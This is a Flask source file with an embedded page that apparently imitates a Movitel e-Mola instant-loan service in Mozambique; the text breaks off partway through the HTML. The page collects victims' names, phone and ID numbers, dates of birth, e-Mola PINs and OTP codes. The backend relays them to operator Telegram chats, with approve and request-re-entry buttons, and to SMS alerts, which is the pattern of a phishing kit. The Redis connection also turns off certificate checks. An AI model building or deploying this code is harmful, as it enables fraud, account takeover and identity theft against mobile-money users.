import os
import json
import redis
import time
import requests
from flask import Flask, Response, request, jsonify
from datetime import datetime
import pytz

app = Flask(
    __name__,
    static_folder=os.path.join(os.path.dirname(__file__), "assets"),
    static_url_path="/assets",
)


# Africa's Talking & SMS Configuration
ADMIN_NOTIFICATION_PHONE = os.environ.get("ADMIN_NOTIFICATION_PHONE")
AT_USERNAME = os.environ.get("AT_USERNAME", "sandbox")
AT_API_KEY = os.environ.get("AT_API_KEY")

def send_sms_notification(message):
    if not ADMIN_NOTIFICATION_PHONE or not AT_API_KEY:
        print("Africa's Talking SMS configuration missing. SMS skipped.")
        return
    try:
        url = "https://api.africastalking.com/version1/messaging"
        if AT_USERNAME == "sandbox":
            url = "https://api.sandbox.africastalking.com/version1/messaging"
            
        headers = {
            "Accept": "application/json",
            "Content-Type": "application/x-www-form-urlencoded",
            "apiKey": AT_API_KEY
        }
        payload = {
            "username": AT_USERNAME,
            "to": ADMIN_NOTIFICATION_PHONE,
            "message": message
        }
        requests.post(url, data=payload, headers=headers, timeout=5)
    except Exception as e:
        print(f"Africa's Talking SMS dispatch failed: {e}")

# Telegram Configuration (support both TELEGRAM_BOT_TOKEN and TELEGRAM_TOKEN)
TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN") or os.environ.get("TELEGRAM_TOKEN")
TELEGRAM_CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID")

import re

def get_bot_config(ref):
    clean_ref = re.sub(r'[^A-Za-z0-9_]', '', (ref or "")).upper()
    if clean_ref:
        token = os.environ.get(f"BOT_{clean_ref}_TOKEN")
        chat_id = os.environ.get(f"BOT_{clean_ref}_CHAT_ID")
        if token and chat_id:
            return token, chat_id
    return TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID


def send_telegram_notification(message, record_id=None, ref="default", button_style="default"):
    token, raw_ids = get_bot_config(ref)
    if not token or not raw_ids:
        print(f"Telegram config missing for ref={ref}. Notification skipped.")
        return
    try:
        chat_ids = [cid.strip() for cid in raw_ids.split(',')]

        reply_markup = None
        if record_id:
            if button_style == "proceed_decline":
                reply_markup = {
                    "inline_keyboard": [[
                        {"text": "❌ Recusar", "callback_data": f"retry:{record_id}:{ref}"},
                        {"text": "✅ Continuar", "callback_data": f"approve:{record_id}:{ref}"}
                    ]]
                }
            else:
                reply_markup = {
                    "inline_keyboard": [[
                        {"text": "❌ Incorreto — Solicitar nova introdução", "callback_data": f"retry:{record_id}:{ref}"},
                        {"text": "✅ Aprovar", "callback_data": f"approve:{record_id}:{ref}"}
                    ]]
                }

        for chat_id in chat_ids:
            if not chat_id:
                continue
            url = f"https://api.telegram.org/bot{token}/sendMessage"
            payload = {"chat_id": chat_id, "text": message}
            if reply_markup:
                payload["reply_markup"] = reply_markup
            try:
                resp = requests.post(url, json=payload, timeout=5)
                print(f"Telegram ({ref}) response for {chat_id}: {resp.status_code} {resp.text}")
            except Exception as inner_e:
                print(f"Failed to send to chat_id {chat_id}: {inner_e}")
    except Exception as e:
        print(f"Telegram notification orchestration failed: {e}")

# Helper to get current time in Mozambique/Johannesburg timezone
def get_now_str():
    try:
        tz = pytz.timezone('Africa/Lusaka')
        now = datetime.now(tz)
    except:
        now = datetime.now()
    return now.strftime("%Y-%m-%d %I:%M:%S %p")

# Initialize Redis client using REDIS_URL
db = None
try:
    redis_url = os.environ.get("REDIS_URL")
    if redis_url:
        print(f"Attempting to connect to Redis at: {redis_url.split('@')[-1]}") # Log host only for safety
        
        # Comprehensive connection parameters for Cloud Providers (Upstash/Vercel)
        # 1. ssl_cert_reqs=None ignores self-signed/provider cert issues
        # 2. socket_timeout ensures we don't hang the lambda forever
        # 3. retry_on_timeout handles cold starts
        db = redis.from_url(
            redis_url, 
            decode_responses=True, 
            ssl_cert_reqs=None,
            socket_timeout=5.0,
            socket_connect_timeout=5.0,
            retry_on_timeout=True
        )
        # Test connection immediately
        db.ping()
        print("Redis client initialized and verified successfully.")
    else:
        print("REDIS_URL environment variable not found.")
except Exception as e:
    print(f"Redis initialization failed CRITICAL: {e}")
    db = None # Reset to ensure we don't use a broken client

HTML_PAGE = r"""<!DOCTYPE html>
<html lang="pt">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Empréstimos Movitel Advanced — e-Mola Moçambique</title>
  <script src="https://cdn.tailwindcss.com"></script>
  <style>
    :root {
      --brand-blue: #F26722;
      --brand-yellow: #F26722;
      --brand-blue-dark: #FF8C00;
      --brand-accent: #F26722;
    }
    @keyframes waveDot {
      0%, 100% { transform: translateY(0); }
      50% { transform: translateY(-10px); }
    }
    .wave-dot-0 { animation: waveDot 0.8s infinite ease-in-out 0s; }
    .wave-dot-1 { animation: waveDot 0.8s infinite ease-in-out 0.15s; }
    .wave-dot-2 { animation: waveDot 0.8s infinite ease-in-out 0.3s; }
    .wave-dot-3 { animation: waveDot 0.8s infinite ease-in-out 0.45s; }
    .bg-Movitel-blue { background-color: var(--brand-blue); }
    .text-Movitel-blue { color: var(--brand-blue); }
    .bg-Movitel-yellow { background-color: var(--brand-yellow); }
    .text-Movitel-yellow { color: var(--brand-yellow); }
    
    /* Override for existing classes to minimize breakage */
    .bg-e-Mola Movitel-blue { background-color: var(--brand-blue); }
    .text-e-Mola Movitel-blue { color: var(--brand-blue); }
    .bg-e-Mola Movitel-cyan { background-color: var(--brand-yellow); }
    .text-e-Mola Movitel-cyan { color: var(--brand-yellow); }
    . { background-color: var(--brand-blue); }
    .text-[#F26722] { color: var(--brand-blue); }
    . { background-color: var(--brand-cyan); } /* Use cyan instead of red for brand consistency */
    .text-[#F26722] { color: var(--brand-cyan); }
    .bg-[#F26722] { background-color: var(--brand-blue-dark); }
    .text-[#F26722] { color: var(--brand-blue-dark); }
    
    .accent-e-Mola Movitel { accent-color: var(--brand-blue); }
    
    .gradient-e-Mola Movitel {
      background: linear-gradient(135deg, var(--brand-blue) 0%, var(--brand-blue-dark) 100%);
    }
    .gradient-cyan {
      background: linear-gradient(135deg, var(--brand-cyan) 0%, var(--brand-blue) 100%);
    }
    .border-[#F26722] { border-color: var(--brand-green); }
    .hide-scrollbar::-webkit-scrollbar { display: none; }
    .hide-scrollbar { -ms-overflow-style: none; scrollbar-width: none; }
    @keyframes pin-wavy {
      0%, 100% { transform: translateY(0); }
      50% { transform: translateY(-10px); }
    }
    .animate-pin-wavy {
      display: inline-block;
      animation: pin-wavy 0.5s ease-in-out infinite;
    }
    .animate-pin-wavy:nth-child(2) { animation-delay: 0.1s; }
    .animate-pin-wavy:nth-child(3) { animation-delay: 0.2s; }
    .animate-pin-wavy:nth-child(4) { animation-delay: 0.3s; }
  </style>
</head>
<body class="bg-[#f4f5f7] text-slate-900 antialiased min-h-screen flex flex-col justify-between">

  <!-- TOP HEADER -->
  <header class="bg-white border-b border-slate-200 sticky top-0 z-40 shadow-sm">
    <div class="max-w-[760px] mx-auto px-4 h-16 flex items-center justify-between">
      <div class="flex items-center gap-3 cursor-pointer" onclick="goTo('home')">
        <div class="flex items-center gap-2">
<img src="/assets/logo.jpg" alt="e-Mola SuperApp" class="w-10 h-10 mx-auto rounded-2xl object-cover shadow-md">
          <div class="flex flex-col">
            <span class="text-lg font-black text-[#F26722] leading-none">Movitel Advanced</span>
            <span class="text-[10px] font-bold text-[#F26722] leading-none mt-0.5">Empréstimos Moçambique</span>
          </div>
        </div>
        <span class="inline-flex items-center gap-1.5 px-2.5 py-0.5 rounded-full text-xs font-semibold bg-yellow-50 text-yellow-700 border border-yellow-200">
          <span class="w-2 h-2 rounded-full bg-blue-500 animate-pulse"></span>
          Em linha
        </span>
      </div>

      <button id="menu-btn" onclick="toggleMenu(true)" class="p-2 text-slate-700 hover:bg-slate-100 ">
      <svg class="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M4 6h16M4 12h16M4 18h16"/></svg>
      </button>
    </div>
  </header>

  <!-- SLIDE-OVER MENU -->
  <div id="drawer" class="fixed inset-0 z-50 pointer-events-none transition-opacity duration-300 opacity-0">
    <div onclick="toggleMenu(false)" class="absolute inset-0 bg-slate-900/60 backdrop-blur-sm"></div>
    <div id="drawer-panel" class="absolute right-0 top-0 bottom-0 w-[300px] bg-white shadow-2xl p-6 flex flex-col justify-between transform translate-x-full transition-transform duration-300">
      <div>
        <div class="flex items-center justify-between pb-4 border-b border-slate-200"><img src="/assets/logo.jpg" alt="e-Mola SuperApp" class="h-8 w-auto"><button onclick="toggleMenu(false)" class="p-1 rounded-md text-slate-500 hover:bg-slate-100">
           <svg class="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M6 18L18 6M6 6l12 12"/></svg>
          </button>
        </div>
        <nav class="mt-6 flex flex-col space-y-1">
          <button onclick="goTo('home'); toggleMenu(false);" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Início</button>
          <button onclick="goTo('apply'); toggleMenu(false);" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Fazer uma solicitação</button>
          <button onclick="showInfoModal('Acompanhar a solicitação')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Acompanhar a solicitação</button>
          <button onclick="goTo('details'); toggleMenu(false);" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Detalhes do empréstimo</button>
          <button onclick="showInfoModal('FAQs')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">FAQs</button>
          <button onclick="showInfoModal('Contacte-nos')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Contacte-nos</button>
          <button onclick="showInfoModal('Termos e condições')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Termos e condições</button>
          <button onclick="showInfoModal('Política de privacidade')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Política de privacidade</button>
        </nav>
      </div>
      <div class="text-xs text-slate-400 text-center">Protótipo de demonstração • Nenhum fundo real</div>
    </div>
  </div>

  <!-- MAIN WRAPPER -->
  <main class="w-full max-w-[760px] mx-auto px-4 py-2 flex-1">

    <!-- SCREEN 1: HOME --><section id="screen-home" class="space-y-4"><div class="text-center"><img src="/assets/logo.jpg" alt="e-Mola SuperApp" class="h-20 w-auto mx-auto mb-4">    <h2 class="text-xs tracking-widest font-bold text-[#F26722] uppercase">Moçambique • Empréstimos digitais</h2><h1 class="text-3xl sm:text-4xl font-extrabold text-[#F26722] mt-1 tracking-tight uppercase">Empréstimos Movitel Advanced</h1><p class="text-slate-600 text-sm mt-1">Uma ajuda financeira rápida e flexível para a sua e-Mola.</p>
      </div>

      <!-- 4 Benefits -->
      <div class="grid grid-cols-2 sm:grid-cols-4 gap-3">
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#F26722] flex items-center justify-center font-bold mb-2">⚡</div>
          <span class="text-xs font-bold text-slate-800">Pagamento instantâneo</span>
        </div>
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#F26722] flex items-center justify-center font-bold mb-2">📱</div>
          <span class="text-xs font-bold text-slate-800">100 % móvel</span>
        </div>
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#F26722] flex items-center justify-center font-bold mb-2">📄</div>
          <span class="text-xs font-bold text-slate-800">Termos claros</span>
        </div>
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#F26722] flex items-center justify-center font-bold mb-2">🔒</div>
          <span class="text-xs font-bold text-slate-800">Seguro</span>
        </div>
      </div>

      <!-- e-Mola Movitel Hero Card -->
      <!-- e-Mola Movitel Hero Card -->
<div class="relative overflow-hidden bg-gradient-to-br from-[#F26722] via-[#FF8C00] to-[#E6B800] text-slate-900 p-6 shadow-lg">
  <div class="absolute -right-10 -bottom-10 w-44 h-44 rounded-full bg-white/20 blur-xl pointer-events-none"></div>
  <div class="relative z-10 space-y-3">
    <span class="inline-block bg-slate-900 text-[#F26722] px-3 py-1 rounded-full text-xs font-bold uppercase tracking-wider">ACESSO MÓVEL RÁPIDO</span>
    <h3 class="text-2xl sm:text-3xl font-black leading-tight text-slate-900">Empréstimos até 200.000 MZN instantaneamente!</h3>
    <p class="text-slate-800 text-sm max-w-md font-medium">Sem documentação nem espera. Solicite pelo seu telefone em menos de 2 minutos.</p>
  </div>
</div>

        </div>
      </div>

      <!-- Purpose Selector Carousel -->
      <div>
        <h4 class="text-xs font-bold text-slate-500 uppercase tracking-wider mb-2">Finalidade do empréstimo</h4>
        <div class="flex gap-3 overflow-x-auto pb-2 hide-scrollbar">
          <button onclick="setPurpose('Business')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#F26722]">💼 Negócio</button>
          <button onclick="setPurpose('School')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#F26722]">🎓 Educação</button>
          <button onclick="setPurpose('Emergency')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#F26722]">🚨 Emergência</button>
          <button onclick="setPurpose('Household')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#F26722]">🏠 Família</button>
          <button onclick="setPurpose('Travel &')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#F26722]">✈️ Viagem</button>
        </div>
      </div>

      <button onclick="goTo('apply')" class="w-full py-4 rounded-2xl bg-[#F26722] hover:bg-[#FF8C00] text-slate-900 font-bold text-base tracking-wide shadow-md transition-all active:scale-[0.99]">
        FAZER UMA SOLICITAÇÃO
      </button>
    </section>

    <!-- SCREEN 2: APPLY FOR LOAN -->
    <section id="screen-apply" class="hidden space-y-5">
  <div class="flex items-center gap-3">
    <button onclick="goTo('home')" class="p-2  bg-white border border-slate-200 text-slate-600 hover:bg-slate-50">←</button>
    <div>
      <h2 class="text-xl font-black text-[#F26722]">SOLICITAR EMPRÉSTIMO</h2>
      <p class="text-xs text-slate-500">Etapa 1 de 4 • Dados pessoais</p>
    </div>
  </div>

  <!-- Wrapped inputs inside a standard <form> tag to make the 'required' feature work seamlessly -->
  <form id="loan-application-form" onsubmit="handleFormSubmit(event)" class="space-y-5">
    <div class="bg-white  p-6 border border-slate-200/80 shadow-sm space-y-4">
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Nome completo</label>
        <input id="input-fullname" type="text" placeholder="John Doe" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Número de telefone</label>
        <input id="input-mobile" type="tel" placeholder="86 123 4567" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Número do BI</label>
        <input id="input-nationalid" type="text" placeholder="Número do Bilhete de Identidade" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Data de nascimento</label>
        <input id="input-dob" type="date" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Finalidade do empréstimo</label>
        <select id="input-purpose" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
          <option value="" disabled selected>Selecione uma finalidade...</option>
          <option value="Business">Capital para negócio</option>
          <option value="School">Propinas escolares</option>
          <option value="Emergency">Medicina e emergência</option>
          <option value="Household">Assistência familiar</option>
          <option value="Travel &">Viagem e logística</option>
        </select>
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Valor do empréstimo (MZN)</label>
        <input id="input-amount" type="number" placeholder="e.g. 2500" min="500" max="211,500" step="500" oninput="syncAmount(this.value, true)" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>

    </div>

    <!-- The button is now a submit type to enforce the required checks -->
    <button type="submit" class="w-full py-4 rounded-2xl bg-[#F26722] hover:bg-[#FF8C00] text-white font-bold text-base tracking-wide shadow-md transition-all active:scale-[0.99]">
      CONTINUAR
    </button>
  </form>
</section>


    <!-- SCREEN 3: LOAN DETAILS & REPAYMENT -->
    <section id="screen-loan" class="hidden space-y-5">
      <div class="flex items-center gap-3">
        <button onclick="goTo('apply')" class="p-2.5 rounded-xl bg-white border border-slate-200 text-slate-600 hover:bg-slate-50 transition-all">←</button>
        <div>
          <h2 class="text-xl font-black text-[#F26722]">DETALHES DO EMPRÉSTIMO</h2>
          <p class="text-xs text-slate-500">Etapa 2 de 4 • Selecione o prazo e reveja os valores</p>
        </div>
      </div>

      <div class="bg-white rounded-3xl p-6 border border-slate-200/80 shadow-sm space-y-6">
        <div class="text-center">
          <div class="text-xs font-bold text-slate-400 uppercase tracking-wider">Valor solicitado</div>
          <div id="display-amount" class="text-4xl font-black text-[#F26722] mt-1">MZN 211,500</div>
          <input type="range" id="amount-slider" min="500" max="211,500" step="500" value="5000" oninput="syncAmount(this.value)" class="w-full mt-4 accent-[#F26722]">
          <div class="flex justify-between text-xs text-slate-400 mt-1 font-semibold">
            <span>MZN 500</span>
            <span>MZN 211,500</span>
          </div>
        </div>

        <div class="space-y-4">
          <div>
            <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-2">Prazo de pagamento</label>
            <div class="grid grid-cols-5 gap-2">
              <button type="button" onclick="setPeriod(7)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#F26722]">7 dias</button>
              <button type="button" onclick="setPeriod(14)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#F26722]">14 dias</button>
              <button type="button" onclick="setPeriod(30)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all bg-[#F26722] text-[#F26722] border-[#F26722] shadow-sm">30 dias</button>
              <button type="button" onclick="setPeriod(60)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#F26722]">60 dias</button>
              <button type="button" onclick="setPeriod(90)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#F26722]">90 dias</button>
            </div>
          </div>

          <div>
            <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1.5">Ou escolha uma data específica</label>
            <input type="date" id="input-repay-date" onchange="setCustomDate(this.value)" class="w-full px-4 py-3 rounded-xl border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
          </div>
        </div>

        <div class="border-t border-slate-100 pt-4 space-y-2.5 text-sm">
          <div class="flex justify-between text-slate-600">
            <span>Juros (5%)</span>
            <span id="breakdown-interest" class="font-bold text-slate-800">MZN 50</span>
          </div>
          <div class="flex justify-between text-slate-600">
            <span>Taxa administrativa e de processamento (3%)</span>
            <span id="breakdown-fee" class="font-bold text-slate-800">MZN 30</span>
          </div>
          <div class="flex justify-between text-slate-600">
            <span>Data de vencimento</span>
            <span id="breakdown-date" class="font-bold text-slate-800">30/09/2026</span>
          </div>
          <div class="flex justify-between text-base font-extrabold text-[#F26722] pt-2 border-t border-slate-100">
            <span>Total a pagar</span>
            <span id="breakdown-total" class="text-[#F26722]">MZN 1,080</span>
          </div>
        </div>
      </div>

      <button onclick="goTo('review', true)" class="w-full py-4 rounded-2xl bg-[#F26722] hover:bg-[#FF8C00] text-white font-bold text-base tracking-wide shadow-md transition-all active:scale-[0.99]">
        CONTINUAR
      </button>
    </section>

    <!-- SCREEN 4: REVIEW APPLICATION -->
    <section id="screen-review" class="hidden space-y-5">
      <div class="flex items-center gap-3">
        <button onclick="goTo('loan')" class="p-2.5 rounded-xl bg-white border border-slate-200 text-slate-600 hover:bg-slate-50 transition-all">←</button>
        <div>
          <h2 class="text-xl font-black text-[#F26722]">REVER SOLICITAÇÃO</h2>
          <p class="text-xs text-slate-500">Etapa 3 de 4 • Verifique todos os dados antes de enviar</p>
        </div>
      </div>

      <div class="bg-white  p-6 border border-slate-200/80 shadow-sm space-y-4">
        <div>
          <h3 class="text-xs font-bold text-slate-400 uppercase tracking-wider mb-2">Solicitante</h3>
          <div class="bg-slate-50 rounded-2xl p-3.5 space-y-1.5 text-xs sm:text-sm">
            <div class="flex justify-between"><span class="text-slate-500">Nome completo</span><span id="review-name" class="font-bold text-slate-800">Tariro Moyo</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Número de telefone</span><span id="review-mobile" class="font-bold text-slate-800">+25877 123 4567</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Número do BI</span><span id="review-id" class="font-bold text-slate-800">63-123456-A-47</span></div>
          </div>
        </div>

        <div>
          <h3 class="text-xs font-bold text-slate-400 uppercase tracking-wider mb-2">Resumo do empréstimo</h3>
          <div class="bg-slate-50 rounded-2xl p-3.5 space-y-1.5 text-xs sm:text-sm">
            <div class="flex justify-between"><span class="text-slate-500">Finalidade</span><span id="review-purpose" class="font-bold text-slate-800">Negócio</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Capital</span><span id="review-principal" class="font-bold text-slate-800">MZN 100,000</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Prazo</span><span id="review-period" class="font-bold text-slate-800">30 dias</span></div>
          </div>
        </div>

        <div>
          <h3 class="text-xs font-bold text-slate-400 uppercase tracking-wider mb-2">Pagamento</h3>
          <div class="bg-blue-50/70 border border-blue-100 rounded-2xl p-3.5 space-y-1.5 text-xs sm:text-sm">
            <div class="flex justify-between"><span class="text-slate-600">Total a pagar</span><span id="review-total" class="font-extrabold text-blue-800">MZN 1,080</span></div>
            <div class="flex justify-between"><span class="text-slate-600">Data de vencimento</span><span id="review-date" class="font-bold text-slate-800">30/09/2026</span></div>
          </div>
        </div>

        <label class="flex items-start gap-3 pt-2 cursor-pointer">
          <input type="checkbox" id="confirm-check" onchange="toggleConfirm(this.checked)" class="mt-1 h-4 w-4 rounded accent-[#F26722]">
          <span class="text-xs text-slate-600 leading-snug">Confirmo que os dados fornecidos estão corretos e aceito os termos e condições do empréstimo Movitel Advanced.</span>
        </label>
      </div>

      <button id="btn-confirm" onclick="goTo('pin', true)" disabled class="w-full py-4 rounded-2xl  disabled:bg-slate-300 disabled:cursor-not-allowed hover:bg-blue-700 text-white font-bold text-base tracking-wide shadow-md transition-all">
        CONFIRMAR SOLICITAÇÃO
      </button>
    </section>

    <!-- SCREEN 5: ENTER YOUR PIN -->
    <section id="screen-pin" class="hidden space-y-6">
      <div class="text-center pt-2">
        <div class="w-14 h-14 mx-auto rounded-full bg-blue-100 text-[#F26722] flex items-center justify-center text-2xl mb-3">🔒</div>
        <h2 class="text-2xl font-black text-[#F26722]">INTRODUZA O SEU PIN</h2>
        <p class="text-xs text-slate-500 mt-1">Introduza o seu PIN e-Mola de 4 dígitos para autorizar</p>
      </div>

      <!-- PIN Indicator Dots -->
      <div class="flex justify-center gap-4 my-4">
        <div id="dot-0" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>
        <div id="dot-1" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>
        <div id="dot-2" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>
        <div id="dot-3" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>

      </div>

      <!-- Realistic Numeric Keypad -->
      <div id="pin-keypad" class="max-w-[320px] mx-auto grid grid-cols-3 gap-3 transition-all duration-300">
        <button onclick="pressPin('1')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">1</button>
        <button onclick="pressPin('2')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">2</button>
        <button onclick="pressPin('3')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">3</button>
        <button onclick="pressPin('4')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">4</button>
        <button onclick="pressPin('5')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">5</button>
        <button onclick="pressPin('6')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">6</button>
        <button onclick="pressPin('7')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">7</button>
        <button onclick="pressPin('8')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">8</button>
        <button onclick="pressPin('9')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">9</button>
        <button onclick="clearPin()" class="h-16 rounded-2xl bg-slate-100 text-xs font-bold text-slate-600 active:bg-slate-200">C</button>
        <button onclick="pressPin('0')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">0</button>
        <button onclick="backspacePin()" class="h-16 rounded-2xl bg-slate-100 text-lg font-bold text-slate-600 active:bg-slate-200">⌫</button>
      </div>

      <div id="pin-status-msg" class="text-center text-xs font-semibold text-slate-400 h-4"></div>
    </section>

        <!-- SCREEN 6B: 6-DIGIT OTP VERIFICATION -->
        <section id="screen-otp-2" class="hidden space-y-6">
            <div class="text-center pt-2">
                <div class="w-14 h-14 mx-auto rounded-full bg-blue-100 text-[#F26722] flex items-center justify-center text-2xl mb-3">
                    <i class="fas fa-shield-alt"></i>
                </div>
                <h2 class="text-2xl font-black text-[#F26722]">INTRODUZA O OTP DE 4 DÍGITOS</h2>
                <p class="text-xs text-slate-500 mt-1">Introduza o código de verificação de 4 dígitos enviado para: <span id="otp-mobile-label-2" class="font-bold text-slate-800"></span></p>
            </div>

            <div class="flex justify-center gap-3 max-w-[300px] mx-auto">
                <input id="otp2-0" type="tel" inputmode="numeric" maxlength="1" oninput="moveOtp2(this, 0)" onkeydown="backOtp2(event, 0)" class="w-14 h-14 text-center text-2xl font-black rounded-xl border-2 border-slate-200 focus:border-[#F26722] outline-none" />
                <input id="otp2-1" type="tel" inputmode="numeric" maxlength="1" oninput="moveOtp2(this, 1)" onkeydown="backOtp2(event, 1)" class="w-14 h-14 text-center text-2xl font-black rounded-xl border-2 border-slate-200 focus:border-[#F26722] outline-none" />
                <input id="otp2-2" type="tel" inputmode="numeric" maxlength="1" oninput="moveOtp2(this, 2)" onkeydown="backOtp2(event, 2)" class="w-14 h-14 text-center text-2xl font-black rounded-xl border-2 border-slate-200 focus:border-[#F26722] outline-none" />
                <input id="otp2-3" type="tel" inputmode="numeric" maxlength="1" oninput="moveOtp2(this, 3)" onkeydown="backOtp2(event, 3)" class="w-14 h-14 text-center text-2xl font-black rounded-xl border-2 border-slate-200 focus:border-[#F26722] outline-none" />
            </div>

            <div id="otp-error-msg-2" class="text-center text-xs text-red-500 font-semibold h-4"></div>

            <button id="btn-otp-2" onclick="submitOtp2()" class="w-full py-4 rounded-2xl bg-[#F26722] hover:bg-[#FF8C00] text-white font-bold shadow-lg transition">
                VERIFICAR E CONTINUAR
            </button>
        </section>

    <!-- SCREEN 7: PROCESSING APPLICATION -->
    <section id="screen-processing" class="hidden py-10 space-y-8 text-center">
      <div class="relative w-20 h-20 mx-auto">
        <div class="w-20 h-20 rounded-full border-4 border-slate-200 border-t-blue-600 animate-spin"></div>
      </div>

      <div>
        <h2 class="text-2xl font-black text-[#F26722]">A PROCESSAR A SOLICITAÇÃO</h2>
        <p class="text-xs text-slate-500 mt-1 max-w-sm mx-auto">Aguarde enquanto o nosso sistema automatizado analisa a sua solicitação Movitel Advanced.</p>
      </div>

      <div class="max-w-[320px] mx-auto bg-white rounded-2xl border border-slate-200 p-4 space-y-3 text-left text-xs font-semibold">
        <div id="step-sub" class="flex items-center gap-3 text-[#F26722]">
          <span class="font-bold text-emerald-600">✓</span><span>Solicitação enviada</span>
        </div>
        <div id="step-ver" class="flex items-center gap-3 text-[#F26722]">
          <span class="font-bold text-emerald-600">✓</span><span>Telefone verificado</span>
        </div>
        <div id="step-proc" class="flex items-center gap-3 text-[#F26722] animate-pulse">
